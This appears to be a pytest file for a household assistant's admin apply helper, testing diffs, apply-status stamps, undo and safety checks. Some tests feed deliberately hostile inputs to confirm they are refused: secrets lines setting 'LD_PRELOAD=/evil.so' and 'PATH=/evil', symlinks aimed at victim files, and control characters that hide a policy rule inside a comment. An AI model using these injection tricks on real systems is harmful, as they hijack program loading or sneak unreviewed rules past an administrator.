    pol_lines = mod._diff_view({}, {}, {"p.lua": b"return {a=1}\n"}, {"p.lua": b"return {a=2}\n"}, {}, {}, [], {})
    assert any("-return {a=1}" in ln for ln in pol_lines) and any("+return {a=2}" in ln for ln in pol_lines)

    # Mutant 2: removed values not shown.
    rem_lines = mod._diff_view({"language": "German"}, {}, {}, {}, {}, {}, [], {})
    assert any("household.language: German -> <absent>" in ln for ln in rem_lines)

    # Mutant 4: links on reading (_read_reg directly on symlink).
    victim = tmp_path / "victim.txt"
    victim.write_text("secret")
    link = tmp_path / "link.txt"
    link.symlink_to(victim)
    with mod._odir(str(tmp_path)) as dfd:
        with pytest.raises(mod.ApplyError, match="symlink"):
            mod._read_reg(dfd, "link.txt")

    # Mutant 5: file size (_read_reg directly just under and past limit).
    exact = tmp_path / "exact.bin"
    exact.write_bytes(b"z" * mod.MAX_FILE_BYTES)
    over = tmp_path / "over.bin"
    over.write_bytes(b"z" * (mod.MAX_FILE_BYTES + 1))
    with mod._odir(str(tmp_path)) as dfd:
        assert len(mod._read_reg(dfd, "exact.bin") or b"") == mod.MAX_FILE_BYTES
        with pytest.raises(mod.ApplyError, match="too large"):
            mod._read_reg(dfd, "over.bin")

    # Mutant 6: forbidden names enforced even if somehow in allowed or dst_map!
    assert mod._forbidden("PATH") and mod._forbidden("LD_PRELOAD") and mod._forbidden("PYTHONHOME")
    assert not mod._forbidden("LLM_API_KEY")
    with pytest.raises(mod.ApplyError, match="disallowed"):
        mod._merge_secrets(None, b"PATH=/evil\n", set(), frozenset({"PATH"}))
    with pytest.raises(mod.ApplyError, match="disallowed"):
        mod._merge_secrets(b"LD_PRELOAD=/evil.so\n", None, {"LD_PRELOAD"}, frozenset({"LD_PRELOAD"}))


@pytest.mark.parametrize("end", ["\r", "\x0b", "\x0c", "\x1c", "\x85", "\u2028", "\u2029", "\u202e"])
def test_a_rule_cannot_slip_into_a_comment_unseen(end: str) -> None:
    mod = _load_apply_helper()
    old = "-- only grown-ups\nif f.child then return 'deny' end\nreturn 'allow'\n"
    new = old.replace("grown-ups\n", f"grown-ups{end}") + "-- harmless\n"
    with pytest.raises(mod.ApplyError, match="control character"):
        mod._text_diff("policies", "a.lua", old.encode(), new.encode())
    shown, _ = mod._text_diff("policies", "a.lua", new.encode(), old.encode())  # root's own old file may have one: it is shown
    assert any(line.startswith("  -") and "if f.child" in line and "grown-ups\\" in line for line in shown)


def test_a_line_that_looks_like_a_header_is_counted_and_measured() -> None:
    mod = _load_apply_helper()
    shown, count = mod._text_diff("policies", "a.lua", b"x\n", b"x\n" + b"++ note\n" * 300)
    assert count == 300 and sum("+++ note" in line for line in shown) == 300
    with pytest.raises(mod.ApplyError, match="5002 characters"):
        mod._text_diff("policies", "a.lua", b"x\n", b"x\n++" + b"a" * 5000 + b"\n")
    shown, count = mod._text_diff("policies", "a.lua", b"-- one\n-- two\nx\n", b"x\n")
    assert count == 2 and [line for line in shown if line.startswith("  -")] == ["  --- one", "  --- two"]


def test_truthful_in_use_uses_stamp_digest_boot_id_and_monotonic_time(home: Home, tmp_path: Path) -> None:
    from household_admin.live import RealLive
    mod = _load_apply_helper()
    etc = tmp_path / "etc"
    etc.mkdir()
    core_info: list[tuple[str, int] | None] = [("boot-a", 1000)]
    live = RealLive(home.ws, core=("127.0.0.1", 8765), clock=home.clock, core_start=lambda: core_info[0], config_dir=str(etc))
    home.engine.live = live
    page = home.owner()

    def write_stamp(*, boot_id: str = "boot-a", mono_us: int = 2000, sec_bytes: bytes | None = None) -> dict[str, Any]:
        hh = json.loads(home.ws.household_path.read_text())
        etc_hh = etc / "household.json"
        etc_hh.write_text(home.ws.household_path.read_text())
        pol = {p.relative_to(home.folder / "policies").as_posix(): p.read_bytes() for p in (home.folder / "policies").rglob("*.lua")} if (home.folder / "policies").is_dir() else {}
        sat = {p.name: p.read_bytes() for p in (home.folder / "satellites").glob("*.toml")} if (home.folder / "satellites").is_dir() else {}
        psec = home.ws.secrets_path.read_bytes() if home.ws.secrets_path.is_file() else b""
        st = mod._stamp_for(hh, pol, sat, psec if sec_bytes is None else sec_bytes, psec, hh_stat=os.lstat(etc_hh))
        st["boot_id"], st["monotonic_us"] = boot_id, mono_us
        (etc / ".onmysayso-stamp.json").write_text(json.dumps(st))
        return st

    # No stamp yet -> draft with exact command.
    st0 = page.op("settings.show")["result"]["apply"]
    assert st0["state"] == "draft" and st0["command"] == "sudo onmysayso-admin-apply" and st0["in_use_since"] is None
    assert any("sudo onmysayso-admin-apply" in t["next"] for t in page.op("overview.show")["result"]["todo"])

    # Stamp written AFTER core started (even if wall clock jumps +1 hour!) -> applied, NOT in_use!
    st = write_stamp(boot_id="boot-a", mono_us=2000)
    assert len(st["digest"]) == 64
    home.clock.now += 3600
    assert page.op("settings.show")["result"]["apply"]["state"] == "applied"

    # Pressing "I have restarted it" never fakes in_use.
    assert page.do("settings.restarted")["apply"]["state"] == "applied"

    # Different boot_id with active core counts as in_use (no wall-clock in_use_since known).
    core_info[0] = ("boot-b", 9999)
    st_reboot = page.op("settings.show")["result"]["apply"]
    assert st_reboot["state"] == "in_use" and st_reboot["in_use_since"] is None
    settings_js = (ROOT / "apps/household-admin/src/household_admin/static/screens/settings.js").read_text()
    assert 'apply.in_use_since ? `Since ${clock(apply.in_use_since)}` : "Yes"' in settings_js

    # Different boot_id with inactive core stays applied.
    core_info[0] = None
    assert page.op("settings.show")["result"]["apply"]["state"] == "applied"

    # Empty boot_id in stamp never claims in_use even with active core.
    write_stamp(boot_id="", mono_us=1000)
    core_info[0] = ("boot-a", 2500)
    assert page.op("settings.show")["result"]["apply"]["state"] == "applied"

    # Same boot_id and monotonic start >= stamp monotonic -> in_use!
    write_stamp(boot_id="boot-a", mono_us=2000)
    core_info[0] = ("boot-a", 2500)
    assert page.op("settings.show")["result"]["apply"]["state"] == "in_use"

    # While in_use, settings.show and overview.show stop claiming the core waits for a restart.
    (home.ws.admin / "restart.json").write_text(json.dumps({"core": 1234.0, "satellites": {}}))
    assert page.op("settings.show")["result"]["waiting"]["core"] is None
    assert not any("waiting for" in t["what"].lower() for t in page.op("overview.show")["result"]["todo"])
    # While applied (not yet restarted), waiting.core is still reported.
    core_info[0] = ("boot-a", 1500)
    assert page.op("settings.show")["result"]["apply"]["state"] == "applied"
    assert page.op("settings.show")["result"]["waiting"]["core"] == 1234.0
    core_info[0] = ("boot-a", 2500)

    # Rotating a key value changes page_secrets_sha -> drops back to draft!
    home.ws.secrets_path.write_text((home.ws.secrets_path.read_text() if home.ws.secrets_path.exists() else "") + "LLM_API_KEY=rotated-key-9999\n")
    assert page.op("settings.show")["result"]["apply"]["state"] == "draft"

    # After --undo writes a new stamp with a later monotonic_us, page drops back to applied!
    write_stamp(boot_id="boot-a", mono_us=5000)
    assert page.op("settings.show")["result"]["apply"]["state"] == "applied"

    # Pending deleted-keys mark drops state to draft.
    core_info[0] = ("boot-a", 6000)
    assert page.op("settings.show")["result"]["apply"]["state"] == "in_use"
    (home.ws.admin / "deleted-keys.json").write_text(json.dumps(["HA_TOKEN"]))
    assert page.op("settings.show")["result"]["apply"]["state"] == "draft"


def test_core_manifest_applied_copy_refuses_symlink(tmp_path: Path) -> None:
    manifests = load_manifests(find_manifests(ROOT))
    sha = "a" * 40
    site_file = tmp_path / "site.toml"
    site_file.write_text(
        'schema = 1\nsite = "t"\n[hosts.h]\ntransport = "local"\n'
        f'[components.core]\nhost = "h"\n[components.core.config]\ncommit = "{sha}"\nllm_url = "http://192.0.2.20:8080"\nllm_model = "m"\n'
    )
    step = next(s for s in steps_for_host(load_site(site_file), manifests, "h", ["core"]) if s.id == "core/household")
    copy_cmd = list(step.params["argv"][2])
    inputs, applied, victim = tmp_path / "inputs", tmp_path / "applied", tmp_path / "victim"
    inputs.write_text("new-inputs\n")
    victim.write_text("keep-me\n")
    applied.symlink_to(victim)
    copy_cmd[copy_cmd.index("/etc/onmysayso/household.inputs")] = str(inputs)
    copy_cmd[copy_cmd.index("/etc/onmysayso/household.applied")] = str(applied)
    done = subprocess.run(copy_cmd, capture_output=True, text=True)
    assert done.returncode != 0 and victim.read_text() == "keep-me\n"


def test_non_loopback_bind_guard_blocks_wildcard_bind() -> None:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        with pytest.raises(AssertionError, match="non-loopback"):
            s.bind(("0.0.0.0", 0))


def test_apply_helper_refresh_page_fills_empty_folder_and_keeps_existing_draft(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    mod = _load_apply_helper()
    src, dst = tmp_path / "empty-page", tmp_path / "etc"
    src.mkdir(mode=0o700)
    dst.mkdir(mode=0o755)
    hh = _valid_household(tmp_path)
    hh["policy"]["dir"] = str(dst / "policies")
    (dst / "household.json").write_text(json.dumps(hh))
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)
    monkeypatch.setattr("sys.stdout.isatty", lambda: False)
    monkeypatch.setattr(mod, "_refresh_page", lambda s, u, h, pol, sat, st, *, consume_deleted: mod._write_page({
        "source": s, "household": json.dumps(mod._policy_dir(h, None)[0], indent=2) + "\n",
        "policies": {k: v.decode() for k, v in pol.items()}, "satellites": {k: v.decode() for k, v in sat.items()},
        "stamp": st, "consume_deleted": consume_deleted,
    }))
    # Fresh empty folder succeeds even without a TTY and fills household.json + admin/applied-stamp.json.
    assert mod.main(_helper_args(src, dst, "--refresh-page")) == 0
    assert (src / "household.json").is_file()
    assert (src / "admin" / "applied-stamp.json").is_file()
    # Second run over an unapplied draft refuses without a TTY and leaves the draft untouched.
    draft = json.loads((src / "household.json").read_text())
    draft["turn_deadline_s"] = 55
    (src / "household.json").write_text(json.dumps(draft))
    assert mod.main(_helper_args(src, dst, "--refresh-page")) == 1
    assert json.loads((src / "household.json").read_text())["turn_deadline_s"] == 55


def test_apply_helper_core_check_thread_limits_and_memory_error(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import pwd
    import sys
    import types
    mod = _load_apply_helper()
    seen_env: list[dict[str, str]] = []
    real_run = subprocess.run

    def rec_run(argv: Any, **kw: Any) -> Any:
        seen_env.append(dict(kw["env"]))
        return real_run(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")})

    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.setattr(pwd, "getpwnam", lambda _u: types.SimpleNamespace(pw_uid=65534, pw_gid=65534))
    monkeypatch.setattr(os, "chown", lambda _p, _u, _g: None)
    monkeypatch.setattr(subprocess, "run", rec_run)

    mod._core_check(
        _valid_household(tmp_path), "policies", {}, {},
        ["LLM_API_KEY", "OPENBLAS_NUM_THREADS", "OMP_NUM_THREADS", "MKL_NUM_THREADS"],
        sys.executable, str(ROOT / "core-py"), "nobody",
    )
    assert len(seen_env) == 1
    for var in ("OPENBLAS_NUM_THREADS", "OMP_NUM_THREADS", "MKL_NUM_THREADS"):
        assert seen_env[0][var] == "1", var

    # MemoryError gives a clear memory message, not "core refused configuration".
    monkeypatch.setattr(
        subprocess, "run",
        lambda argv, **kw: subprocess.CompletedProcess(argv, 1, "", "Traceback...\nMemoryError\n"),
    )
    with pytest.raises(mod.ApplyError, match="out of memory"):
        mod._core_check(_valid_household(tmp_path), "policies", {}, {}, [], sys.executable, str(ROOT / "core-py"), "nobody")

    # On Linux, verify address-space limit passes with OpenBLAS/OMP/MKL threads limited to 1.
    if sys.platform == "linux":
        probe = (
            "import os, resource, sys\n"
            "lim = int(sys.argv[1])\n"
            "_, hard = resource.getrlimit(resource.RLIMIT_AS)\n"
            "cap = lim if hard == resource.RLIM_INFINITY else min(lim, hard)\n"
            "resource.setrlimit(resource.RLIMIT_AS, (cap, cap))\n"
            "import numpy\n"
        )
        r_one = real_run(
            [sys.executable, "-I", "-c", probe, str(mod.CHECK_MEMORY_BYTES)],
            env={"PATH": "/usr/bin:/bin", "OPENBLAS_NUM_THREADS": "1", "OMP_NUM_THREADS": "1", "MKL_NUM_THREADS": "1"},
            capture_output=True, text=True,
        )
        assert r_one.returncode == 0, r_one.stderr


def test_apply_helper_shows_rights_and_word_lists_as_sets() -> None:
    from onmysayso_voice.speakerid.access import HIGH_HARM, PROFILES
    mod = _load_apply_helper()
    # Standalone CAP_PROFILES / HIGH_HARM_CAPS must stay identical to access.py.
    assert mod.HIGH_HARM_CAPS == frozenset(c.name for c in HIGH_HARM if c.name)
    assert mod.CAP_PROFILES == {
        role: frozenset(c.name for c in mask if c.name)
        for role, mask in PROFILES.items()
    }

    # Adult account with caps absent -> list missing TIMERS shows a single removed TIMERS line.
    old_hh = {"devices": [{"device_id": "mic1", "attested_accounts": {"a": {"person": "P", "ceiling": "adult"}}}]}
    adult_minus_timers = sorted(mod.CAP_PROFILES["adult"] - mod.HIGH_HARM_CAPS - {"TIMERS"})
    new_hh = {"devices": [{"device_id": "mic1", "attested_accounts": {"a": {"person": "P", "ceiling": "adult", "caps": adult_minus_timers}}}]}
    diff_rem = mod._diff_view(old_hh, new_hh, {}, {}, {}, {}, [], {})
    assert diff_rem == [
        "1 change:",
        "household.devices.0.attested_accounts.a.caps: removed TIMERS",
    ]
    # Re-enabling TIMERS (popping caps back to absent) shows added TIMERS.
    diff_add = mod._diff_view(new_hh, old_hh, {}, {}, {}, {}, [], {})
    assert diff_add == [
        "1 change:",
        "household.devices.0.attested_accounts.a.caps: added TIMERS",
    ]

    # List -> list for rights and decisions.routes shows added/removed words, never indices.
    diff_words = mod._diff_view(
        {"decisions": {"routes": ["timers", "lights", "weather"]}, "mcp": {"servers": [{"command": ["a", "b"]}]}},
        {"decisions": {"routes": ["timers", "weather", "music"]}, "mcp": {"servers": [{"command": ["b", "a"]}]}},
        {}, {}, {}, {}, [], {},
    )
    assert "household.decisions.routes: removed lights" in diff_words
    assert "household.decisions.routes: added music" in diff_words
    # Ordered lists like command stay indexed!
    assert "household.mcp.servers.0.command.0: a -> b" in diff_words
    assert "household.mcp.servers.0.command.1: b -> a" in diff_words
    # Reordered list with same set is never silently dropped.
    diff_reorder = mod._diff_view(
        {"decisions": {"routes": ["a", "b"]}},
        {"decisions": {"routes": ["b", "a"]}},
        {}, {}, {}, {}, [], {},
    )
    assert diff_reorder[0] == "2 changes:"


def test_apply_helper_undo_warns_when_page_still_holds_removed_key_and_ctrl_c_says_nothing_changed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    mod = _load_apply_helper()
    real_run = subprocess.run
    monkeypatch.setattr(
        subprocess, "run",
        lambda argv, **kw: subprocess.CompletedProcess(argv, 0, "", "") if argv[0] == "systemctl" else real_run(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")}),
    )
    monkeypatch.setattr(mod, "_refresh_page", lambda s, u, hh, pol, sat, st, *, consume_deleted: mod._write_page({
        "source": s, "household": json.dumps(mod._policy_dir(hh, None)[0], indent=2) + "\n",
        "policies": {k: v.decode() for k, v in pol.items()}, "satellites": {k: v.decode() for k, v in sat.items()},
        "stamp": st, "consume_deleted": consume_deleted,
    }))
    base_hh = _valid_household(tmp_path)
    base_hh["llm"].pop("api_key_env", None)
    src, dst = _seed_src_dst(tmp_path, doc=base_hh, secrets_text="HA_TOKEN=keep-ha-token\n")
    # Apply adding LLM_API_KEY and llm.api_key_env so backup 1 has neither.
    hh_with_key = json.loads(json.dumps(base_hh))
    hh_with_key["llm"]["api_key_env"] = "LLM_API_KEY"
    (src / "household.json").write_text(json.dumps(hh_with_key))
    (src / "secrets.env").write_text("HA_TOKEN=keep-ha-token\nLLM_API_KEY=secret-undo-value\n")
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 0
    capsys.readouterr()

    # Ctrl-C at the apply question says Nothing changed.
    doc = json.loads((src / "household.json").read_text())
    doc["turn_deadline_s"] = 44
    (src / "household.json").write_text(json.dumps(doc))
    _fake_tty(monkeypatch, [])
    def _raise_int(_prompt: str = "") -> str:
        raise KeyboardInterrupt()
    monkeypatch.setattr("builtins.input", _raise_int)
    assert mod.main(_helper_args(src, dst)) == 1
    assert "Nothing changed." in capsys.readouterr().err
    assert json.loads((dst / "household.json").read_text())["turn_deadline_s"] == 20

    # Ctrl-C at the undo question says Nothing changed.
    assert mod.main(_helper_args(src, dst, "--undo")) == 1
    assert "Nothing changed." in capsys.readouterr().err
    assert "LLM_API_KEY" in files.read_env(dst / "secrets.env")

    # Declining undo does not print the leftover-key note.
    _fake_tty(monkeypatch, ["1", "no"])
    assert mod.main(_helper_args(src, dst, "--undo")) == 1
    assert "page still holds this key" not in capsys.readouterr().out

    # Confirming undo removes LLM_API_KEY from /etc and warns that the page still holds it (without printing its value).
    _fake_tty(monkeypatch, ["1", "yes", "no"])
    assert mod.main(_helper_args(src, dst, "--undo")) == 0
    out = capsys.readouterr().out
    assert "LLM_API_KEY" not in files.read_env(dst / "secrets.env")
    assert "LLM_API_KEY" in files.read_env(src / "secrets.env")
    assert "key.LLM_API_KEY" in out and "the page still holds this key; remove it there too" in out
    assert "secret-undo-value" not in out

    # Ctrl-C at the restart prompt AFTER applying does NOT say Nothing changed.
    (src / "household.json").write_text(json.dumps(doc))
    prompts = iter(["yes"])
    def _yes_then_ctrl_c(_prompt: str = "") -> str:
        try:
            return next(prompts)
        except StopIteration:
            raise KeyboardInterrupt() from None
    _fake_tty(monkeypatch, [])
    monkeypatch.setattr("builtins.input", _yes_then_ctrl_c)
    assert mod.main(_helper_args(src, dst)) == 0
    captured = capsys.readouterr()
    assert "not restarting" in captured.out and "Nothing changed." not in (captured.out + captured.err)
    assert json.loads((dst / "household.json").read_text())["turn_deadline_s"] == 44


def test_truthful_in_use_matches_real_file_all_four_rows_and_clock_cases(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    from household_admin import demo
    from household_admin.auth import Auth
    from household_admin.engine import Engine
    from household_admin.live import REFRESH_COMMAND, RealLive
    from household_admin.operations import registry
    from household_admin.pairing import Pairings
    from household_admin.store import Workspace

    mod = _load_apply_helper()
    real_run = subprocess.run
    monkeypatch.setattr(
        subprocess, "run",
        lambda argv, **kw: subprocess.CompletedProcess(argv, 0, "", "") if argv[0] == "systemctl" else real_run(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")}),
    )
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.setattr(mod, "_refresh_page", lambda s, u, hh, pol, sat, st, *, consume_deleted: mod._write_page({
        "source": s, "household": json.dumps(mod._policy_dir(hh, None)[0], indent=2) + "\n",
        "policies": {k: v.decode() for k, v in pol.items()}, "satellites": {k: v.decode() for k, v in sat.items()},
        "stamp": st, "consume_deleted": consume_deleted,
    }))

    boot_id = "boot-real"
    monkeypatch.setattr(mod, "_boot_id", lambda: boot_id)
    now_wall = time.time()
    now_mono = time.monotonic()
    clock_now = [now_wall + 10.0]
    core_info: list[tuple[str, int] | None] = [(boot_id, int((now_mono - 5.0) * 1_000_000))]

    def make_live(src: Path, dst: Path) -> RealLive:
        ws = Workspace(src, environ={}, clock=lambda: clock_now[0])
        auth = Auth(ws.admin, clock=lambda: clock_now[0], device_digests=lambda: [])
        live = RealLive(ws, core=("127.0.0.1", 8765), clock=lambda: clock_now[0], core_start=lambda: core_info[0], config_dir=str(dst))
        _ = Engine(ws, live, auth, Pairings(lambda: clock_now[0]), registry, lambda: clock_now[0])
        return live

    # Row 1: fresh install — core already runs with household.json written 30s earlier -> first stamp takes file time -> in_use!
    src1, dst1 = tmp_path / "r1-src", tmp_path / "r1-dst"
    src1.mkdir(mode=0o700)
    dst1.mkdir(mode=0o755)
    hh1 = _valid_household(tmp_path)
    hh1["policy"]["dir"] = str(dst1 / "policies")
    (dst1 / "policies").mkdir(mode=0o755)
    hh1_path = dst1 / "household.json"
    hh1_path.write_text(json.dumps(hh1, indent=2) + "\n")
    os.utime(hh1_path, (now_wall - 30.0, now_wall - 30.0))
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)
    monkeypatch.setattr("sys.stdout.isatty", lambda: False)
    assert mod.main(_helper_args(src1, dst1, "--refresh-page")) == 0
    live1 = make_live(src1, dst1)
    st1 = live1.apply_status()
    assert st1["state"] == "in_use"
    assert abs(st1["applied_at"] - (now_wall - 30.0)) < 1.0
    # If household.json was modified AFTER core started, first stamp -> applied (not in_use).
    (dst1 / ".onmysayso-stamp.json").unlink()
    os.utime(hh1_path, (now_wall - 1.0, now_wall - 1.0))
    assert mod.main(_helper_args(src1, dst1, "--refresh-page")) == 0
    assert live1.apply_status()["state"] == "applied"

    # Row 2: hand edit in /etc/onmysayso/household.json -> page says changed outside; after core restart + --refresh-page -> in_use (not draft).
    src2, dst2 = tmp_path / "r2-src", tmp_path / "r2-dst"
    src2.mkdir(mode=0o700)
    dst2.mkdir(mode=0o755)
    hh2 = _valid_household(tmp_path)
    hh2["policy"]["dir"] = str(dst2 / "policies")
    (dst2 / "policies").mkdir(mode=0o755)
    hh2_path = dst2 / "household.json"
    hh2_path.write_text(json.dumps(hh2, indent=2) + "\n")
    os.utime(hh2_path, (now_wall - 30.0, now_wall - 30.0))
    assert mod.main(_helper_args(src2, dst2, "--refresh-page")) == 0
    live2 = make_live(src2, dst2)
    assert live2.apply_status()["state"] == "in_use"
    # Hand edit changes household.json with newer mtime.
    hh2_edited = json.loads(json.dumps(hh2))
    hh2_edited["language"] = "German"
    hh2_path.write_text(json.dumps(hh2_edited, indent=2) + "\n")
    os.utime(hh2_path, (now_wall - 2.0, now_wall - 2.0))
    st2_before = live2.apply_status()
    assert st2_before["state"] == "draft"
    assert st2_before["command"] == REFRESH_COMMAND
    assert "changed outside this page" in st2_before["message"].lower()
    # Core restarts after hand edit, then --refresh-page rebuilds the stamp so it fits the new file.
    core_info[0] = (boot_id, int((now_mono - 0.5) * 1_000_000))
    _fake_tty(monkeypatch, ["yes"])
    assert mod.main(_helper_args(src2, dst2, "--refresh-page")) == 0
    assert live2.apply_status()["state"] == "in_use"
    # --refresh-page also replaces a corrupt stamp and a stamp with wrong digest or missing file metadata.
    (dst2 / ".onmysayso-stamp.json").write_text("{not json")
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)
    monkeypatch.setattr("sys.stdout.isatty", lambda: False)
    assert mod.main(_helper_args(src2, dst2, "--refresh-page")) == 0
    assert live2.apply_status()["state"] == "in_use"
    bad_stamp = json.loads((dst2 / ".onmysayso-stamp.json").read_text())
    bad_stamp.pop("household_mtime_ns", None)
    (dst2 / ".onmysayso-stamp.json").write_text(json.dumps(bad_stamp))
    assert mod.main(_helper_args(src2, dst2, "--refresh-page")) == 0
    assert "household_mtime_ns" in json.loads((dst2 / ".onmysayso-stamp.json").read_text())

    # Row 3: key undone, then removed on the page -> "No changes." still writes fresh stamp and clears deleted-keys.json -> in_use!
    src3, dst3 = _seed_src_dst(tmp_path / "r3", doc=hh2, secrets_text="HA_TOKEN=keep-ha-token\n")
    hh3_base = json.loads(json.dumps(hh2))
    hh3_base["llm"].pop("api_key_env", None)
    hh3_base["policy"]["dir"] = str(dst3 / "policies")
    (dst3 / "household.json").write_text(json.dumps(hh3_base, indent=2) + "\n")
    (src3 / "household.json").write_text(json.dumps(hh3_base, indent=2) + "\n")
    (src3 / "secrets.env").write_text("HA_TOKEN=keep-ha-token\n")
    (dst3 / "secrets.env").write_text("HA_TOKEN=keep-ha-token\n")
    hh3_key = json.loads(json.dumps(hh3_base))
    hh3_key["llm"]["api_key_env"] = "LLM_API_KEY"
    (src3 / "household.json").write_text(json.dumps(hh3_key, indent=2) + "\n")
    (src3 / "secrets.env").write_text("HA_TOKEN=keep-ha-token\nLLM_API_KEY=secret-row3-value\n")
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src3, dst3)) == 0
    _fake_tty(monkeypatch, ["1", "yes", "no"])
    assert mod.main(_helper_args(src3, dst3, "--undo")) == 0
    # User removes LLM_API_KEY on the page (leaving HA_TOKEN and a pending deleted-keys.json entry).
    (src3 / "secrets.env").write_text("HA_TOKEN=keep-ha-token\n")
    (src3 / "admin" / "deleted-keys.json").write_text(json.dumps(["LLM_API_KEY"]))
    (src3 / "admin" / "deleted-files.json").write_text(json.dumps({"policies": {"old.lua": "a" * 64}}))
    core_info[0] = (boot_id, int((time.monotonic() + 2.0) * 1_000_000))
    live3 = make_live(src3, dst3)
    assert live3.apply_status()["state"] == "draft"
    capsys.readouterr()
    _fake_tty(monkeypatch, [])
    assert mod.main(_helper_args(src3, dst3)) == 0
    assert "No changes." in capsys.readouterr().out
    assert json.loads((src3 / "admin" / "deleted-keys.json").read_text()) == []
    assert json.loads((src3 / "admin" / "deleted-files.json").read_text()) == {}
    assert live3.apply_status()["state"] == "in_use"

    # Row 4: rollback + reinstall — old admin/applied-stamp.json remains in page folder, /etc stamp is gone -> draft (NOT in_use)!
    r4_parent = tmp_path / "r4"
    r4_parent.mkdir()
    src4 = demo.make_folder(r4_parent)
    dst4 = tmp_path / "r4-dst"
    dst4.mkdir(mode=0o755)
    hh4 = json.loads((src4 / "household.json").read_text())
    pol4 = {p.relative_to(src4 / "policies").as_posix(): p.read_bytes() for p in (src4 / "policies").rglob("*.lua")} if (src4 / "policies").is_dir() else {}
    sat4 = {p.name: p.read_bytes() for p in (src4 / "satellites").glob("*.toml")} if (src4 / "satellites").is_dir() else {}
    psec4 = (src4 / "secrets.env").read_bytes() if (src4 / "secrets.env").is_file() else b""
    (dst4 / "household.json").write_text(json.dumps({"version": 1, "devices": []}))
    old_stamp = mod._stamp_for(hh4, pol4, sat4, psec4, psec4)
    old_stamp["boot_id"] = boot_id
    old_stamp["monotonic_us"] = 1
    (src4 / "admin" / "applied-stamp.json").write_text(json.dumps(old_stamp))
    live4 = make_live(src4, dst4)
    st4 = live4.apply_status()
    assert st4["state"] == "draft" and st4["command"] == "sudo onmysayso-admin-apply"

    # Extra case A: stamp from the future -> NOT in_use, asks for --refresh-page.
    future_stamp = json.loads((dst2 / ".onmysayso-stamp.json").read_text())
    future_stamp["applied_at"] = clock_now[0] + 3600.0
    (dst2 / ".onmysayso-stamp.json").write_text(json.dumps(future_stamp))
    st_future = live2.apply_status()
    assert st_future["state"] == "draft" and st_future["command"] == REFRESH_COMMAND
    # --refresh-page on a household.json with future mtime writes monotonic_us=0 and stays draft.
    (dst2 / ".onmysayso-stamp.json").unlink()
    os.utime(hh2_path, (now_wall + 3600.0, now_wall + 3600.0))
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)
    monkeypatch.setattr("sys.stdout.isatty", lambda: False)
    assert mod.main(_helper_args(src2, dst2, "--refresh-page")) == 0
    assert json.loads((dst2 / ".onmysayso-stamp.json").read_text())["monotonic_us"] == 0
    assert live2.apply_status()["state"] == "draft"

    # Extra case B: clock jumped backward after stamp, then household.json edited to a timestamp older than stamp's applied_at.
    os.utime(hh2_path, (now_wall - 20.0, now_wall - 20.0))
    (dst2 / ".onmysayso-stamp.json").unlink()
    assert mod.main(_helper_args(src2, dst2, "--refresh-page")) == 0
    core_info[0] = (boot_id, int((now_mono - 1.0) * 1_000_000))
    assert live2.apply_status()["state"] == "in_use"
    saved_clock = clock_now[0]
    clock_now[0] = now_wall - 3600.0  # clock jumped backward by 1 hour
    st_back = live2.apply_status()
    assert st_back["state"] == "draft" and st_back["command"] == REFRESH_COMMAND
    # Edit household.json while clock is behind (new mtime < old mtime AND < old applied_at).
    os.utime(hh2_path, (now_wall - 3600.0, now_wall - 3600.0))
    st_back_edit = live2.apply_status()
    assert st_back_edit["state"] == "draft" and st_back_edit["command"] == REFRESH_COMMAND
    assert "changed outside this page" in st_back_edit["message"].lower()
    clock_now[0] = saved_clock

    # Extra case C: household.json replaced by one with an older date (even with normal clock) -> changed outside!
    os.utime(hh2_path, (now_wall - 20.0, now_wall - 20.0))
    (dst2 / ".onmysayso-stamp.json").unlink()
    assert mod.main(_helper_args(src2, dst2, "--refresh-page")) == 0
    assert live2.apply_status()["state"] == "in_use"
    replacement = dst2 / ".hh-older.json"
    replacement.write_text(hh2_path.read_text())
    os.utime(replacement, (now_wall - 7200.0, now_wall - 7200.0))
    os.replace(replacement, hh2_path)
    st_older = live2.apply_status()
    assert st_older["state"] == "draft" and st_older["command"] == REFRESH_COMMAND
    assert "changed outside this page" in st_older["message"].lower()
